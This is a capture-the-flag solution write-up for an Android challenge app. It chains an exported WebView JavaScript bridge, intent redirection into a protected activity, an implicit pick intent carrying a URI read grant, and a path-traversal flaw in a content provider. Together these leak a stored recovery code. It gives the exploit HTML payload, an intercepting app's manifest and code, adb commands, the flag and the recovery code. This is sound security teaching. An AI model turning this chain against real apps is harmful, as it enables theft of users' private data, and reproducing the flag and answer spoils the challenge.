# Nimbus — solution

```
rectf26{1nt3nt_r3d1r3ct10n_v14_w3bv13w_js_1nt3rf4c3}
```

A four-link Android exploit chain, in the style of TCP1P's mobile challenges:
exported WebView + JS bridge → intent redirection into a **non-exported**
activity → implicit `ACTION_PICK` carrying a URI grant → app ContentProvider
leak. The recovery code then buys the flag at the gateway.

---

## 1. Read the manifest

```
$ aapt2 dump xmltree --file AndroidManifest.xml dist/nimbus.apk
  ...
  E: activity   name=".ShareActivity"   exported=true
  E: activity   name=".PickerActivity"  exported=false
  E: provider   name=".VaultProvider"   exported=false
                authorities="com.northwind.nimbus.vault"
                grantUriPermissions=true
```

`ShareActivity` is exported — that is the entry point. `PickerActivity` is
freely reachable *from inside the app* but not by us. The provider is not
exported either, but it **grants URI permissions**.

## 2. `ShareActivity` — WebView + JS bridge

`ShareActivity.onCreate`:

```java
WebView wv = new WebView(this);
wv.getSettings().setJavaScriptEnabled(true);
wv.addJavascriptInterface(new Bridge(), "nimbus");
setContentView(wv);
String url = getIntent().getStringExtra("url");
if (url != null) wv.loadUrl(url);

public class Bridge {
    @JavascriptInterface
    public void open(String uri) {
        Intent i = Intent.parseUri(uri, Intent.URI_INTENT_SCHEME);
        startActivity(i);
    }
}
```

So any app (or `adb shell am start`) can feed `url` to an arbitrary page, and
JavaScript running there can call `nimbus.open(...)`. `Intent.parseUri` on an
`intent://...` URI can **name any component of the app** and set its extras /
data — that is the intent-redirection primitive (Oversecured: *Access to app
protected components*).

## 3. `PickerActivity` — an implicit `ACTION_PICK` with a URI grant

```java
Uri data = getIntent().getData();
Intent pick = new Intent(Intent.ACTION_PICK);
pick.setData(data);
pick.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
startActivityForResult(pick, 1);
```

`PickerActivity` is not exported, but our JS bridge redirect starts it from
inside the app. It then fires an **implicit** `ACTION_PICK` carrying the URI and
`FLAG_GRANT_READ_URI_PERMISSION` — so whichever app answers the `PICK` gets
temporary read permission on that URI.

## 4. `VaultProvider` — path traversal out of the vault

```java
private File fileFor(Uri uri) {
    String p = uri.getPath();
    while (p.startsWith("/")) p = p.substring(1);
    if (p.startsWith("../") || p.equals("..")) {
        return null;                          // "block traversal out of the vault"
    }
    File base = new File(getContext().getFilesDir(), "vault");
    return new File(base, p);
}
```

The guard only rejects a path that **starts** with `../` — but the path is
joined into `new File(base, p)` verbatim. One leading segment slips past the
check, and the OS resolves the dots:

```
content://com.northwind.nimbus.vault/notes/../../../shared_prefs/nimbus_prefs.xml
```

`files/vault/notes/..` → `files/vault` → `files` → `/data/data/com.northwind.nimbus`
→ `shared_prefs/nimbus_prefs.xml`.

And that is where the code actually lives now. The vault folder only holds a
pointer (`files/vault/recovery.txt`):

```
recovery code rotated - kept in app preferences (nimbus_prefs)
```

`Vault.ensure()`:

```java
SharedPreferences sp = ctx.getSharedPreferences("nimbus_prefs", Context.MODE_PRIVATE);
sp.edit().putString("recovery", recovery()).commit();
```

So the plain `content://…/recovery.txt` only yields the pointer; the traversal
is needed to get `/data/data/com.northwind.nimbus/shared_prefs/nimbus_prefs.xml`,
which contains `<string name="recovery">60f14f09a82d9187cdb1a2f7</string>`.

## 5. The exploit

**a. Host the page** (the "web service"). `solution/exploit/page.html` — note
the traversal URI:

```html
<script>
nimbus.open("intent://com.northwind.nimbus.vault/notes/../../../shared_prefs/nimbus_prefs.xml#Intent;scheme=content;component=com.northwind.nimbus/.PickerActivity;end");
</script>
```

```
adb reverse tcp:8000 tcp:8000
python3 -m http.server 8000        # serves page.html
```

**b. Build the harvest app** (`solution/exploit/`). It registers an activity
for the implicit pick:

```xml
<intent-filter android:priority="999">
    <action android:name="android.intent.action.PICK" />
    <category android:name="android.intent.category.DEFAULT" />
    <data android:scheme="content" />
    <data android:host="com.northwind.nimbus.vault" />
</intent-filter>
```

and reads the URI it is granted:

```java
if ((i.getFlags() & Intent.FLAG_GRANT_READ_URI_PERMISSION) != 0) {
    InputStream in = getContentResolver().openInputStream(i.getData());
    ...
}
```

```
adb install dist/nimbus.apk
adb install harvest.apk
```

**c. Pull the trigger** — start the exported share activity with our URL:

```
adb shell am start -n com.northwind.nimbus/.ShareActivity \
    --es url "http://127.0.0.1:8000/page.html"
```

The WebView loads our page → `nimbus.open(...)` → `PickerActivity` →
`ACTION_PICK` → our activity receives the traversal URI with a read grant →
`openInputStream` returns the preferences XML:

```xml
<map>
    <string name="recovery">60f14f09a82d9187cdb1a2f7</string>
</map>
```

## 6. Redeem the code

```
$ curl -s -X POST http://<host>:8124/unseal \
       -H 'Content-Type: application/json' \
       -d '{"recovery":"60f14f09a82d9187cdb1a2f7"}'
{"flag": "rectf26{1nt3nt_r3d1r3ct10n_v14_w3bv13w_js_1nt3rf4c3}"}
```

## Static path (what `solve.py` does)

No emulator needed to prove the chain. The recovery code is produced by
`Vault.recovery()`:

```java
byte[] b = Base64.decode(VaultData.BLOB, Base64.DEFAULT);
for (int i = 0; i < b.length; i++) b[i] ^= (0x23 + i * 5);
```

`solve.py` pulls `classes.dex` from the APK, walks its string table for the
base64 literal, reverses the XOR, and posts the resulting code to the gateway.

---

## References

- TCP1P CTF mobile writeups (the challenge style this is modelled on — exported
  WebView activity, JS bridge, intent redirection, implicit PICK + URI grant):
  https://hackmd.io/@avila-pwn-notes/S1a16gqb6
- Oversecured, *Android: Access to app protected components* (intent
  redirection: parse an `intent://` URI and `startActivity` it, reach
  non-exported components): https://oversecured.com/blog/android-access-to-app-protected-components
- Oversecured, *Android security checklist: WebView* (JS interfaces reachable
  from an attacker-controlled page): https://oversecured.com/blog/android-security-checklist-webview
- Oversecured, *Android deep link vulnerabilities*: https://oversecured.com/blog/android-deep-link-vulnerabilities
- Android `Intent.FLAG_GRANT_READ_URI_PERMISSION` (temporary read grant on a
  content URI):
  https://developer.android.com/reference/android/content/Intent#FLAG_GRANT_READ_URI_PERMISSION
- Android `WebView.addJavascriptInterface`:
  https://developer.android.com/reference/android/webkit/WebView#addJavascriptInterface(java.lang.Object,%20java.lang.String)
- CWE-926: Improper Export of Android Application Components:
  https://cwe.mitre.org/data/definitions/926.html
